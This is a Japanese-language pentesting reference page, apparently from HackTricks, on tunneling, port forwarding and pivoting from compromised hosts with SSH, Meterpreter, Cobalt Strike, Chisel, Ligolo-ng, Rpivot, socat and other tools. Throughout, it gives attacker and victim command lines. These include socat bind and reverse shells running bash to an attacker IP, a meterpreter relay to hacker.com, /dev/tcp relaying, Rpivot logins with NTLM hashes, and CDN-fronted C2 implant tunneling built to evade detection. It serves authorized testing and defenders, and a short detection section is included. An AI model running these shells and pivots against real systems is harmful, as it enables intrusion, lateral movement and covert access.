# <span class="translation-source-anchor" id="tunneling-and-port-forwarding"></span>トンネリングとポートフォワーディング

{{#include ../banners/hacktricks-training.md}}

ローカルのHTTPまたはTCPサービスをパブリックリレー経由で公開する方法については、[ローカルサービスをインターネットに公開する](expose-local-to-the-internet.md)を参照してください。この章では、ホスト間の転送とピボットについて説明します。

## <span class="translation-source-anchor" id="nmap-tip"></span>Nmapのヒント

> [!WARNING]
> NmapのプロキシサポートはTCP接続に限られ、ping、ポートスキャン、OS検出スキャンには影響しません。スキャナーがSOCKSプロキシの背後にある場合は、**ホスト検出を無効にし**（`-Pn`）、**TCP connectスキャン**（`-sT`）を使用します。<sup>[[5]](#references)</sup>

## **Bash**

**ホスト -> ジャンプ -> 内部A -> 内部B**

最後のコマンドでは、Evil-WinRMの`-u`および`-i`オプションを使ってアカウントとWinRMホストを指定します。WinRMのデフォルトポートは5985です。<sup>[[4]](#references)</sup>

```bash
# On the jump server connect the port 3333 to the 5985
mknod backpipe p;
nc -lvnp 5985 0<backpipe | nc -lvnp 3333 1>backpipe

# On InternalA accessible from Jump and can access InternalB
## Expose port 3333 and connect it to the winrm port of InternalB
exec 3<>/dev/tcp/internalB/5985
exec 4<>/dev/tcp/Jump/3333
cat <&3 >&4 &
cat <&4 >&3 &

# From the host, you can now access InternalB from the Jump server
evil-winrm -u username -i Jump
```

## **SSH**

OpenSSHでは、暗号化されたチャネルを介して、X11接続、任意のTCPポート、Unixドメインソケットを転送できます。<sup>[[6]](#references)</sup>

SSHグラフィカル接続（X）

`-Y`は信頼されたX11転送を有効にし、`-C`は転送データの圧縮を要求します。<sup>[[6]](#references)</sup>

```bash
ssh -Y -C <user>@<ip> #-Y is less secure but faster than -X
```

### <span class="translation-source-anchor" id="remote-port2port"></span>リモートPort2Port

SSHサーバーに新しいポートを開き、別のポートへ転送

リモート（`-R`）転送ではSSHサーバー側で待ち受け、ローカル側に接続します。明示的なバインドアドレスにより、その待受ポートに接続できるインターフェースを指定します。<sup>[[6]](#references)</sup>

```bash
ssh -R 0.0.0.0:10521:127.0.0.1:1521 user@10.0.0.1 #Local port 1521 accessible in port 10521 from everywhere
```

```bash
ssh -R 0.0.0.0:10521:10.0.0.1:1521 user@10.0.0.1 #Remote port 1521 accessible in port 10521 from everywhere
```

### Port2Port

ローカルポート --> 侵害されたホスト（SSH） --> Third_box:Port

ローカル（`-L`）転送ではクライアント側で待ち受け、SSHサーバー側から転送先に接続します。<sup>[[6]](#references)</sup>

```bash
ssh -i ssh_key <user>@<ip_compromised> -L <attacker_port>:<ip_victim>:<remote_port> [-p <ssh_port>] [-N -f]  #This way the terminal is still in your host
#Example
sudo ssh -L 631:<ip_victim>:631 -N -f -l <username> <ip_compromised>
```

### <span class="translation-source-anchor" id="port2hostnet-proxychains"></span>ポートからホストネットワークへの転送（proxychains）

ローカルポート --> 侵害されたホスト（SSH） --> 任意の接続先

ダイナミック（`-D`）転送では、リモート側から接続を開くローカルSOCKS4/SOCKS5リスナーを作成します。<sup>[[6]](#references)</sup>

```bash
ssh -f -N -D <attacker_port> <username>@<ip_compromised> #All sent to local port will exit through the compromised server (use as proxy)
```

### <span class="translation-source-anchor" id="multi-hop-with-proxyjump"></span>ProxyJumpによるマルチホップ接続

`-J`/`ProxyJump`を使うと、カンマ区切りで指定した1台以上のジャンプホストを経由してターゲットに接続できます。転送オプションは最終SSH接続に適用されるため、以下のSOCKSリスナーは最初の踏み台ではなく、`internal-target`から接続先に接続します。これにより、踏み台ホストにログインして、そこで2つ目のSSHクライアントを起動する必要がなくなります。<sup>[[6]](#references)</sup>

```bash
# Reach the final SSH server through two bastions
ssh -J user1@jump1:22,user2@jump2:22 user3@internal-target

# Create a local SOCKS proxy whose connections exit from internal-target
ssh -J user1@jump1,user2@jump2 -N -D 127.0.0.1:1080 user3@internal-target
```

踏み台ホスト固有のオプションは`~/.ssh/config`に記述してください。接続先向けのコマンドライン設定は、中継ホストには自動的に適用されません。<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-port-forwarding"></span>リバースポートフォワーディング

内部ホストからDMZを経由して自分のホストへリバースシェルを取得する場合に便利です。

サーバーの`GatewayPorts`設定によって、リモートフォワードがループバック以外にバインドできるかどうかが決まります。デフォルトは`no`です。<sup>[[7]](#references)</sup>

```bash
ssh -i dmz_key -R <dmz_internal_ip>:443:0.0.0.0:7000 root@10.129.203.111 -vN
# Now you can send a rev to dmz_internal_ip:443 and capture it in localhost:7000
# Note that port 443 must be open
# Also, remmeber to edit the /etc/ssh/sshd_config file on Ubuntu systems
# and change the line "GatewayPorts no" to "GatewayPorts yes"
# to be able to make ssh listen in non internal interfaces in the victim (443 in this case)
```

### <span class="translation-source-anchor" id="vpn-tunnel"></span>VPNトンネル

このroot権限を使う例では、両方のホストにトンネルデバイスを作成します。サーバーでtun転送が許可されている必要があり、選択したアカウントがtunデバイスにアクセスできなければなりません。ここでは`PermitRootLogin yes`を設定して`root`アカウントを使う方法があります。<sup>[[6]](#references)[[7]](#references)</sup>\
`PermitRootLogin yes`\
`PermitTunnel yes`

```bash
ssh root@server -w any:any #This will create Tun interfaces in both devices
ip addr add 1.1.1.2/32 peer 1.1.1.1 dev tun0 #Client side VPN IP
ip link set tun0 up #Activate the client side network interface
ip addr add 1.1.1.1/32 peer 1.1.1.2 dev tun0 #Server side VPN IP
ip link set tun0 up #Activate the server side network interface
```

サーバー側で転送を有効にする

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
iptables -t nat -A POSTROUTING -s 1.1.1.2 -o eth0 -j MASQUERADE
```

クライアント側に新しいルートを設定する

```
route add -net 10.0.0.0/16 gw 1.1.1.1
```

> [!NOTE]
> **セキュリティ – Terrapin攻撃（CVE-2023-48795）**  
> OpenSSH 9.6では、Terrapinのトランスポート初期段階における完全性攻撃に対抗するため、strict-KEX拡張が追加されました。可能な場合は両方のピアを更新し、古い実装については、転送されたチャネルがバージョンだけで保護されていると決めつけず、ベンダーのガイダンスに従ってください。<sup>[[8]](#references)</sup>

## SSHUTTLE

ホストを経由して、サブネット宛てのすべての**トラフィック**を**トンネリング**し、**ssh**で転送できます。**サブネット** \
たとえば、10.10.10.0/24宛てのすべてのトラフィックを転送する場合

`sshuttle`はSSH経由の透過的なプロキシ機能を提供し、以下の例のようにサブネットとカスタムSSHコマンドを指定できます。<sup>[[9]](#references)</sup>

```bash
pip install sshuttle
sshuttle -r user@host 10.10.10.10/24
```

秘密鍵を使って接続する

```bash
sshuttle -D -r user@host 10.10.10.10 0/0 --ssh-cmd 'ssh -i ./id_rsa'
# -D : Daemon mode
```

## Meterpreter

Metasploitの`portfwd`はローカルおよびリモートのフォワーディングに対応しています。一方、SOCKSプロキシモジュールはセッションルートまたは`autoroute`との連携を想定しており、ここでの例ではデフォルトでポート1080をリッスンします。<sup>[[10]](#references)[[11]](#references)[[12]](#references)</sup>

### Port2Port

ローカルポート --> 侵害されたホスト（アクティブセッション） --> Third_box:Port

```bash
# Inside a meterpreter session
portfwd add -l <attacker_port> -p <Remote_port> -r <Remote_host>
```

### SOCKS

```bash
background# meterpreter session
route add <IP_victim> <Netmask> <Session> # (ex: route add 10.10.10.14 255.255.255.0 8)
use auxiliary/server/socks_proxy
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

別の方法：

```bash
background #meterpreter session
use post/multi/manage/autoroute
set SESSION <session_n>
set SUBNET <New_net_ip> #Ex: set SUBNET 10.1.13.0
set NETMASK <Netmask>
run
use auxiliary/server/socks_proxy
set VERSION 4a
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

## Cobalt Strike

Cobalt StrikeのBeaconは、Beacon経由でSOCKS4a/SOCKS5接続を中継できます。`rportfwd`は侵害されたホスト上でバインドし、`rportfwd_local`はCobalt Strikeクライアントから接続先への接続を開始します。<sup>[[13]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="socks-proxy"></span>SOCKSプロキシ

Beacon経由でトラフィックをルーティングするインターフェース上で、Team Serverのポートを開きます。<sup>[[13]](#references)</sup>

```bash
beacon> socks 1080
[+] started SOCKS4a server on: 1080

# Set port 1080 as proxy server in proxychains.conf
proxychains nmap -n -Pn -sT -p445,3389,5985 10.10.17.25
```

### rPort2Port

> [!WARNING]
> この場合、**ポートはTeam ServerではなくBeaconホスト上で開かれ**、トラフィックはTeam Serverに送られ、そこから指定されたホスト:ポートに転送されます。<sup>[[14]](#references)</sup>

```bash
rportfwd [bind port] [forward host] [forward port]
rportfwd stop [bind port]
```

リバースポートフォワーディングのマニュアルには、次の動作が記載されています。<sup>[[14]](#references)</sup>

- Beaconのリバースポートフォワードは、**個々のマシン間で中継するのではなく、Team Serverへトラフィックをトンネルする**ように設計されています。
- トラフィックはP2Pリンクを含め、**BeaconのC2トラフィック内でトンネルされます**。
- 高いポート番号を使えば通常は特権ポートの制限を回避できますが、対象OSのポリシーと既存のリスナーは引き続き適用されます。

### <span class="translation-source-anchor" id="rport2port-local"></span>rPort2Portローカル

> [!WARNING]
> この場合、**ポートはTeam ServerではなくBeaconホスト上で開かれ**、**トラフィックはTeam ServerではなくCobalt Strikeクライアントに送られ**、そこから指定されたホスト:ポートに転送されます。<sup>[[14]](#references)</sup>

```bash
rportfwd_local [bind port] [forward host] [forward port]
rportfwd_local stop [bind port]
```

## <span class="translation-source-anchor" id="yggdrasil-userspace-overlay-with-yggstack"></span>yggstackを使ったYggdrasilユーザー空間オーバーレイ

[Yggstack](https://github.com/yggdrasil-network/yggstack)は、TUNインターフェースや管理者権限を必要とせずに、Yggdrasilの暗号化IPv6メッシュに参加します。オーバーレイへの接続用にローカルのSOCKS5リスナーを提供し、双方向のTCP転送にも対応します。<sup>[[64]](#references)</sup> ピボットから設定済みのピアに到達できる必要があり、オペレーターのエンドポイントも、そのオーバーレイアドレスに到達するためにメッシュに参加している必要があります。<sup>[[65]](#references)</sup>

設定ファイルを生成し、到達可能なピアURIを`Peers`セクションに追加し、SOCKSリスナーまたはリモートポート公開モードを選択します。<sup>[[64]](#references)[[65]](#references)</sup>後者では、`127.0.0.1:8080`にバインドされたサービスを、通常のインターネット上ではなく、ノードのYggdrasilアドレスのポート`18080`で公開します。パブリックメッシュでは、他のオーバーレイノードから公開されたサービスに到達できる場合があるため、ピア接続はアクセス制御の境界にはなりません。<sup>[[64]](#references)[[66]](#references)</sup>以下のコマンドは、同じノードを別々に実行する例です。<sup>[[64]](#references)</sup>

```bash
./yggstack -genconf > yggdrasil.conf
# Add a peer URI to the Peers section of yggdrasil.conf first.
./yggstack -useconffile yggdrasil.conf -socks 127.0.0.1:1080
./yggstack -useconffile yggdrasil.conf -remote-tcp 18080:127.0.0.1:8080
```

Goエージェントは、別個の`yggstack`プロセスを起動する代わりに、ユーザー空間スタックを組み込むことができます。ESETは、起動のたびに新しいEd25519 IDを生成してオーバーレイのIPv6アドレスを変更し、開示されるノードメタデータを制限するため、空の`NodeInfo`と`NodeInfoPrivacy`を設定した実装を公開しました。メッシュ内のHTTPSエンドポイントと通信し、オーバーレイアドレスを介してローカルTCPリスナーを公開できました。<sup>[[64]](#references)[[67]](#references)</sup>

このオーバーレイにより、通常の外向き通信の観測から最終的な宛先を隠せる場合がありますが、ピア接続や、直接のピアから見える送信元IPアドレスは隠せません。Yggdrasilは匿名性を提供しません。<sup>[[66]](#references)[[67]](#references)</sup>暗号化された通信と匿名性の違いについては、[ネットワークプライバシーと匿名接続](../privacy/network-privacy-and-anonymous-connectivity.md)を参照してください。

## <span class="translation-source-anchor" id="tailcat-accountless-userspace-tcp-forwarding"></span>Tailcat：アカウント不要のユーザー空間TCP転送

Tailcatは、Tailscaleのコントロールプレーンを使わずに、WireGuard/NATトラバーサル/DERPのデータプレーンを利用します。Tailscaleアカウントも管理者権限も必要なく、ホストルートをインストールしたりDNSを変更したりすることもありません。[Tailscale Serve/Funnel](expose-local-to-the-internet.md#tailscale-funnel--serve)やプロセス内の[BOFScale tailnet](#bofscale---cdn-fronted-in-process-tailnet)とは異なり、サーバーは*tailcatアドレス*を帯域外で共有します。クライアントはそのアドレスを使って、リモートノードが提供するポートに接続します。<sup>[[62]](#references)</sup>

リモートノードのポート`4444`でTCPサービスがすでに待ち受けている場合は、そこで`serve`を起動し、表示されたアドレスをクライアント側の`forward`に渡します。2つ目のコマンドはデフォルトで`127.0.0.1:18080`にバインドするため、通常のTCPソケットしかサポートしないローカルプロセスでも、このループバックポートに接続できます。その通信はTailcatによってリモートポート`4444`へ転送されます。<sup>[[62]](#references)</sup> ポート番号はTailcat固有のものではありません。<sup>[[62]](#references)</sup>

```bash
# Remote node with a service on localhost:4444
tailcat serve 4444
# Client node; replace the placeholder with the address printed above
tailcat forward <tc-address> 18080:4444
```

アドレスにはサーバーのWireGuard公開鍵と、現在のリリースではデフォルトで事前共有鍵が含まれます。これは認証情報として扱ってください。制限のないサーバーは、そのアドレスを知っているピアからの接続を受け入れます。一時的なアドレスはサーバーの終了とともに使えなくなります。保存済みの`default`キーを使うと、通常の`serve`は次回以降の実行でも同じアドレスを再利用するため、起動メッセージを確認し、アドレスが漏れる可能性がある場合は`serve --allow`でクライアントを制限してください。<sup>[[62]](#references)</sup>

接続には直接のUDP経路またはDERPリレーを利用できます。専用のC2ドメインを用意する必要はありませんが、ネットワーク上のアクティビティが見えなくなるわけではありません。<sup>[[62]](#references)[[63]](#references)</sup>

## <span class="translation-source-anchor" id="bofscale---cdn-fronted-in-process-tailnet"></span>BOFScale - CDNフロントのプロセス内tailnet

[BOFScale](https://github.com/NetSPI/BOFscale)は、TUNドライバーやサービスをインストールせずに、変更を加えたTailscaleオーバーレイをWindows C2インプラント内で実行します。その3つのコンポーネントは、非同期CGo `c-shared` `tailscaled` BOF-PE、ローカルAPIと通信する小型のC++ BOF-PE、そして非同期`socksportfwd` TCP-to-SOCKS5ブリッジです。<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="cdn-compatible-ts2021-and-derp"></span>CDN対応のTS2021とDERP

Tailscaleは通常、NoiseベースのTS2021コントロールチャネルとDERPリレーに、独自のHTTPアップグレードを使用します。BOFScaleはこれらのバイトストリームを維持しつつ、RFC 6455 WebSocketに載せて転送します。具体的には`Sec-WebSocket-Protocol: ts2021`または`derp`を使用するため、オペレーターが管理するHeadscale/DERPオリジンを、標準のWebSocketアップグレードのみを受け付けるCDNの背後に配置できます。パッチ適用済みクライアントは、HTTP `500`の後にTS2021をWebSocket経由で再試行し、HTTP `426`の後にDERPを再試行します。また、DERP WebSocketダイヤラーがホストのプロキシ設定に従うようにします。BOFは`TS_DEBUG_DERP_WS_CLIENT=1`を設定し、失敗が確認されている最初の試行をスキップします。<sup>[[53]](#references)[[54]](#references)</sup>

CDNとオリジンプロキシは、`/ts2021`および`/derp`へのWebSocketアップグレードを維持し、`/key`を通常のHTTPとして転送する必要があります。また、リレーセッションは無期限に開いたままになることがあるため、内部の読み書きタイムアウトを無効にしてください。付属のHeadscale設定では`verify_clients`が有効になっており、オペレーターが組み込んだDERPマップのみが公開されます。また、Tailscaleが運営するリレーへのフォールバックを防ぐため、`derp.urls`は空のままです。<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="in-process-daemon-and-named-pipe-control"></span>プロセス内デーモンと名前付きパイプによる制御

上書きされない限り、BOFエントリポイントは`tailscaled`を`-tun=userspace-networking`、`-state mem:`、`-no-logs-no-support`を指定して起動し、その後UUID名のパイプを作成します。Goの標準出力と標準エラー出力はOSパイプ経由でBeacon出力APIに転送されるため、デーモン全体とGoランタイムは常駐しますが、状態やログがTailscaleのディレクトリに書き込まれることはありません。<sup>[[53]](#references)[[54]](#references)</sup>

軽量クライアントは、そのパイプ経由でTailscaleのHTTP/1.0ローカルAPIを再現します。デーモンの`safesocket`レイヤーがパイプのクライアントになりすまし、`Tailscale-Cap: 125`を送信し、ローカルAPIを`up`、`down`、`status`、に割り当てるため、パイプを`SECURITY_SQOS_PRESENT | SECURITY_IMPERSONATION`で開きます。ルート広告、シャットダウン操作に割り当てます。<sup>[[53]](#references)[[54]](#references)</sup>

> [!WARNING]
> デーモンにシャットダウンを要求した後、手動でマッピングしたGo BOF-PEをアンロードしないでください。ランタイムやガベージコレクターのゴルーチンが、ローダーによってアンマップされたメモリから実行を続ける可能性があります。`tailscaled`は使い捨てプロセスで実行し、最終クリーンアップのためにそのプロセスを終了してください。<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="bridge-host-originated-traffic-through-userspace-socks5"></span>ユーザー空間SOCKS5を介してホスト発のトラフィックを中継する

受信したtailnet接続と広告されたサブネットルートはユーザー空間のネットワークスタック内で機能しますが、侵害されたホスト上の通常のプロセスには、オーバーレイへのOSルートがありません。そのため`socksportfwd`は、被害ホスト側のTCPポートで待ち受け、デーモンの`0.0.0.0:1080`リスナーとSOCKS5の`NO AUTH`をネゴシエートし、tailnet内の宛先に対して`CONNECT`を発行して、双方向のデータを非同期に中継します。宛先がMagicDNS名の場合は`ATYP_DOMAIN`を使用するため、Windowsのリゾルバーに名前を公開せずに`tailscaled`が名前を解決します。<sup>[[53]](#references)[[54]](#references)</sup>

以下に最小限のオペレーター操作例を示します。このCDN設計を経由できないため、オペレーターノードとインプラントの両方でパッチ適用済みバイナリを使用する必要があります。<sup>[[53]](#references)[[54]](#references)</sup>

```bash
HEADSCALE_HOSTNAME=<cdn-hostname> docker compose up
# Start tailscaled as an asynchronous BOF and copy its printed pipe name
tailscaled
tailscale --socket '\\.\pipe\<uuid>' up --auth-key <key> --login-server https://<cdn-hostname>
tailscale --socket '\\.\pipe\<uuid>' set --advertise-routes <victim-cidr>
socksportfwd --t <operator-magicdns-name> --tp 8888 --p 8888
```

ローカルフォワードを使うと、見かけ上の認証リスナーと中継ツールを分離できます。侵害されたホストのバインド済みポートにマシンを認証させ、その接続をtailnet経由で`ntlmrelayx`に転送し、さらにAD CS、LDAP、HTTP、SMB、またはその他の互換性のあるターゲットへ中継します。脆弱性固有の手順については、[WebDAV NTLM強制認証](../windows-hardening/ntlm/places-to-steal-ntlm-creds.md#webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie)と [ESC8によるAD CSへの中継](../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8)を参照してください。BOFScaleはトランスポートにすぎません。<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="detection"></span>検出

単独では弱い指標を一つずつ見るのではなく、複数の組み合わせを探してください。通常Goベースではないプロセス内のGoランタイム、寛容なSDDL `D:(A;;GA;;;WD)`を持つUUIDパイプ、予期しない`0.0.0.0:1080`のSOCKSリスナー、CDNアドレスへの長時間継続するTLS WebSocket接続です。TLS検査を行う場合、所有プロセスが認可済みの`tailscaled`サービスでないにもかかわらず、`Sec-WebSocket-Protocol: derp`または`ts2021`が使われていたら検知してください。リポジトリの`bofscale.yar`ルールには、3つのBOF-PEコンポーネントすべてのメモリシグネチャが含まれています。<sup>[[53]](#references)[[54]](#references)</sup>

## reGeorg

[https://github.com/sensepost/reGeorg](https://github.com/sensepost/reGeorg)

このプロジェクトには、`tunnel.aspx`、`tunnel.ashx`、`tunnel.jsp`、`tunnel.php`などのWebトンネルエンドポイントが用意されています。ローカルプロキシを起動する前に、対応するエンドポイントを1つアップロードしてください。<sup>[[15]](#references)</sup>

```bash
python reGeorgSocksProxy.py -p 8080 -u http://upload.sensepost.net:8080/tunnel/tunnel.jsp
```

## Chisel

リリースページからダウンロードできます：[https://github.com/jpillora/chisel](https://github.com/jpillora/chisel)\
ChiselはSSHで保護された接続を使用し、HTTP経由でTCP/UDPトラフィックを転送します。互換性のあるクライアントとサーバーのビルドを使用し、選択したリリースのコマンド構文を確認してください。<sup>[[16]](#references)</sup>

### SOCKS

```bash
./chisel server -p 8080 --reverse #Server -- Attacker
./chisel-x64.exe client 10.10.14.3:8080 R:socks #Client -- Victim
#And now you can use proxychains with port 1080 (default)

./chisel server -v -p 8080 --socks5 #Server -- Victim (needs to have port 8080 exposed)
./chisel client -v 10.10.10.10:8080 socks #Attacker
```

### <span class="translation-source-anchor" id="port-forwarding"></span>ポートフォワーディング

```bash
./chisel_1.7.6_linux_amd64 server -p 12312 --reverse #Server -- Attacker
./chisel_1.7.6_linux_amd64 client 10.10.14.20:12312 R:4505:127.0.0.1:4505 #Client -- Victim
```

## wstunnel

[`wstunnel`](https://github.com/erebe/wstunnel)は、WebSocket、HTTP/2、またはWebTransport（QUIC上のHTTP/3）経由で、静的または動的なフォワードを転送します。現在のビルドでは、TCP、UDP、Unixソケット、stdio、SOCKS5、HTTPプロキシ、およびLinuxの透過型プロキシリスナーを、フォワードモードとリバースモードの両方でサポートしています。<sup>[[52]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-socks5-pivot"></span>リバースSOCKS5ピボット

攻撃者側でサーバーを実行し、`-R`を使ってピボットから外向きに接続させます。この方向では、SOCKS5リスナーは**サーバー**上に作成され、要求された接続は**クライアント／ピボット**のネットワークから発信されます。<sup>[[52]](#references)</sup>

```bash
# Attacker: use a certificate valid for pivot.example
wstunnel server --tls-certificate cert.pem --tls-private-key key.pem wss://0.0.0.0:443

# Pivot: expose an attacker-side, loopback-only SOCKS5 listener
wstunnel client --tls-verify-certificate \
  -R 'socks5://127.0.0.1:1080' wss://pivot.example:443

# Attacker
proxychains nmap -n -Pn -sT -p 445,3389 10.10.10.0/24
```

リバーススタティックフォワードも同じ方向で動作します。たとえば、次の設定では、ピボットから到達できる`10.10.10.20:445`を、攻撃者側のループバックポート`8445`で公開します。<sup>[[52]](#references)</sup>

```bash
wstunnel client --tls-verify-certificate \
  -R 'tcp://127.0.0.1:8445:10.10.10.20:445' wss://pivot.example:443
```

### <span class="translation-source-anchor" id="egress-and-transport-details"></span>外向き接続とトランスポートの詳細

- 明示的なHTTPプロキシを経由するには、クライアントに`-p http://user:pass@proxy:8080`を追加します。`curl`などのクライアントで`socks5h://127.0.0.1:1080`を使う（またはアプリケーションでプロキシ経由のDNSを有効にする）と、内部ホスト名はローカルのリゾルバーに漏れることなく、トンネルの先で解決されます。<sup>[[52]](#references)</sup>
- `wss://`はTLSで保護されたWebSocketを選択します。`https://`クライアントはHTTP/2を選択しますが、リバースプロキシやCDNによるバッファリング、またはHTTP/1への変換によって双方向ストリームが壊れることがよくあります。このモードをテストする際は、wstunnelサーバーを直接公開してください。<sup>[[52]](#references)</sup>
- `wts://`はQUIC経由のWebTransportを選択します。サーバーを`--enable-webtransport`（または`wts://`のリッスンURL）を指定して起動し、リッスンポートでUDPを許可してください。このモードは、TCPを転送する従来型のHTTP `CONNECT`プロキシを経由できません。<sup>[[52]](#references)</sup>

> [!WARNING]
> 上流プロジェクトは、組み込みの自己署名証明書をプライバシー保護として扱わないよう警告しています。有効なカスタム証明書と`--tls-verify-certificate`（またはmTLS）を使用し、リモートアクセスが意図されている場合を除いてプロキシリスナーをループバックに限定してください。また、機密性が重要な場合は、すでに安全なプロトコルをトンネルしてください。<sup>[[52]](#references)</sup>

## Ligolo-ng

[https://github.com/nicocha30/ligolo-ng](https://github.com/nicocha30/ligolo-ng)

Ligolo-ngのクイックスタートでは、プロキシ上のTUNインターフェース、エージェントの証明書フィンガープリント検証、およびトンネル先ネットワークへのルート設定について説明しています。<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="tunneling"></span>トンネリング

```bash
# Start proxy server and automatically generate self-signed TLS certificates -- Attacker
sudo ./proxy -selfcert
# Create an interface named "ligolo" -- Attacker
interface_create --name "ligolo"
# Print the currently used certificate fingerprint -- Attacker
certificate_fingerprint
# Start the agent with certification validation -- Victim
./agent -connect <ip_proxy>:11601 -v -accept-fingerprint <fingerprint>
# Select the agent -- Attacker
session
1
# Start the tunnel on the proxy server -- Attacker
tunnel_start --tun "ligolo"
# Display the agent's network configuration -- Attacker
ifconfig
# Create a route to the agent's specified network -- Attacker
interface_add_route --name "ligolo" --route <network_address_agent>/<netmask_agent>
# Display the tun interfaces -- Attacker
interface_list
```

### <span class="translation-source-anchor" id="agent-binding-and-listening"></span>エージェントのバインドとリッスン

Ligolo-ngでは、エージェント上にリスナーを追加してプロキシ側のアドレスへ転送できます。また、予約済みの`240.0.0.0/4`範囲をルーティングすることで、エージェントのローカルサービスに到達できます。<sup>[[18]](#references)[[19]](#references)</sup>

```bash
# Establish a tunnel from the proxy server to the agent
# Create a TCP listening socket on the agent (0.0.0.0) on port 30000 and forward incoming TCP connections to the proxy (127.0.0.1) on port 10000 -- Attacker
listener_add --addr 0.0.0.0:30000 --to 127.0.0.1:10000 --tcp
# Display the currently running listeners on the agent -- Attacker
listener_list
```

### <span class="translation-source-anchor" id="access-agents-local-ports"></span>エージェントのローカルポートにアクセス

```bash
# Establish a tunnel from the proxy server to the agent
# Create a route to redirect traffic for 240.0.0.1 to the Ligolo-ng interface to access the agent's local services -- Attacker
interface_add_route --name "ligolo" --route 240.0.0.1/32
```

## Rpivot

[https://github.com/klsecservices/rpivot](https://github.com/klsecservices/rpivot)

Rpivotは被害者側からリバーストンネルを開始し、攻撃者側のループバックアドレスでSOCKS4プロキシを公開します。READMEには、NTLMプロキシの認証情報とハッシュのオプションについても記載されています。<sup>[[20]](#references)</sup>

```bash
attacker> python server.py --server-port 9999 --server-ip 0.0.0.0 --proxy-ip 127.0.0.1 --proxy-port 1080
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999
```

**NTLMプロキシ**経由でピボット

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --password P@ssw0rd
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --hashes 9b9850751be2515c8231e5189015bbe6:49ef7638d69a01f26d96ed673bf50c45
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

Socatでは、`TCP-LISTEN`、`EXEC`、`SOCKS4A`、`OPENSSL`、`PROXY`などのアドレスタイプを組み合わせられます。以下の例では、ドキュメントに記載されたこれらのエンドポイントを組み合わせています。<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="bind-shell"></span>バインドシェル

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP4:<victim_ip>:1337
```

### <span class="translation-source-anchor" id="reverse-shell"></span>リバースシェル

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

### Port2Port

```bash
socat TCP4-LISTEN:<lport>,fork TCP4:<redirect_ip>:<rport> &
```

### <span class="translation-source-anchor" id="port2port-through-socks"></span>SOCKS経由のPort2Port

```bash
socat TCP4-LISTEN:1234,fork SOCKS4A:127.0.0.1:google.com:80,socksport=5678
```

### <span class="translation-source-anchor" id="meterpreter-through-ssl-socat"></span>SSL Socat経由のMeterpreter

```bash
#Create meterpreter backdoor to port 3333 and start msfconsole listener in that port
attacker> socat OPENSSL-LISTEN:443,cert=server.pem,cafile=client.crt,reuseaddr,fork,verify=1 TCP:127.0.0.1:3333
```

```bash
victim> socat.exe TCP-LISTEN:2222 OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|TCP:hacker.com:443,connect-timeout=5
#Execute the meterpreter
```

被害者側のコンソールで、最後の行の代わりに次のコマンドを実行すると、socatでドキュメント化されている`PROXY`アドレスタイプを使って、**認証なしのプロキシ**を経由できます。<sup>[[21]](#references)</sup>

```bash
OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|PROXY:hacker.com:443,connect-timeout=5|TCP:proxy.lan:8080,connect-timeout=5
```

[https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/](https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/)

### <span class="translation-source-anchor" id="ssl-socat-tunnel"></span>SSL Socatトンネル

**/bin/shコンソール**

クライアント側とサーバー側の両方で証明書を作成する

```bash
# Execute these commands on both sides
FILENAME=socatssl
openssl genrsa -out $FILENAME.key 1024
openssl req -new -key $FILENAME.key -x509 -days 3653 -out $FILENAME.crt
cat $FILENAME.key $FILENAME.crt >$FILENAME.pem
chmod 600 $FILENAME.key $FILENAME.pem
```

```bash
attacker-listener> socat OPENSSL-LISTEN:433,reuseaddr,cert=server.pem,cafile=client.crt EXEC:/bin/sh
victim> socat STDIO OPENSSL-CONNECT:localhost:433,cert=client.pem,cafile=server.crt
```

### <span class="translation-source-anchor" id="remote-port2port-1"></span>リモートPort2Port

ローカルのSSHポート（22）を攻撃者ホストの443ポートに接続する

```bash
attacker> sudo socat TCP4-LISTEN:443,reuseaddr,fork TCP4-LISTEN:2222,reuseaddr #Redirect port 2222 to port 443 in localhost
victim> while true; do socat TCP4:<attacker>:443 TCP4:127.0.0.1:22 ; done # Establish connection with the port 443 of the attacker and everything that comes from here is redirected to port 22
attacker> ssh localhost -p 2222 -l www-data -i vulnerable #Connects to the ssh of the victim
```

## Plink.exe

PlinkはPuTTYのコマンドライン接続ツールで、SSH転送オプションは`ssh`と同様です。<sup>[[22]](#references)</sup>

SSHポートには大文字の`-P`を使用します。`-pw`は互換性のために残されていますが、プロセス一覧にパスワードが表示されるため、可能な場合は鍵認証または`-pwfile`を使用してください。<sup>[[22]](#references)[[23]](#references)</sup>

